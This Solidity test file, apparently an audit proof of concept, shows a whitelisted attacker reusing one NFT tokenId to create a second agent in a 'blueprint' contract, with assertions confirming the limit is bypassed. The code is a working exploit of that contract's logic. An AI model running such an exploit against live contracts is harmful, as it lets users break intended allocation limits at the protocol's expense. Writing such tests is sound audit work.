// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L05_r1 is ExhibitHarness {
    MockERC721 public nft;
    address public attacker = makeAddr("attacker");

    function _setupState() private {
        _impact("token_decimals", 18);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // owner whitelists the attacker (normal promotion flow)
        blueprint.addWhitelistAddress(attacker);

        // attacker owns the NFT tokenId (normal setup for createAgentWithNFT)
        nft.mint(attacker, 1);

        _attacker(attacker);
        _protocol(address(blueprint));
    }

    function _createAgent(bytes32 pid) private returns (bytes32 reqId) {
        reqId = blueprint.createAgentWithNFT(
            pid, "ipfs://proposal", dummyAddress, "app.crestal.network", 1
        );
    }

    function exploit() internal override {
        _setupState();

        // --- legitimate first agent creation by the whitelisted attacker ---
        vm.startPrank(attacker);
        bytes32 pidA = bytes32(uint256(0xAAA1));
        bytes32 reqA = _createAgent(pidA);
        vm.stopPrank();

        // sanity: first agent created, whitelist status untouched by NFT path
        assertTrue(reqA != bytes32(0), "first agent not created");
        assertTrue(
            blueprint.requestDeploymentStatus(reqA).status != BlueprintCore.Status.Init,
            "first request missing"
        );

        // --- attack: same tokenId, fresh projectId, second agent ---
        bytes32 pidB = bytes32(uint256(0xBBB2));
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pidB, "ipfs://proposal", dummyAddress, "app.crestal.network", uint256(1)
        );
        bool ok = _bypass("whitelistUserCreatesMultipleAgentsWithSameNFT", address(blueprint), data);
        assertTrue(ok, "second agent creation with same tokenId failed");

        // assert harmful effect: two agents exist for one whitelist slot / one NFT
        bytes32 reqB = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqB != reqA, "no second deployment request recorded");
        assertTrue(
            blueprint.requestDeploymentStatus(reqB).status != BlueprintCore.Status.Init,
            "second request not registered"
        );
        assertTrue(
            blueprint.isWhitelistUser(attacker) && blueprint.whitelistUsers(attacker) != BlueprintCore.Status.Pickup,
            "whitelist slot was consumed unexpectedly"
        );
    }
}
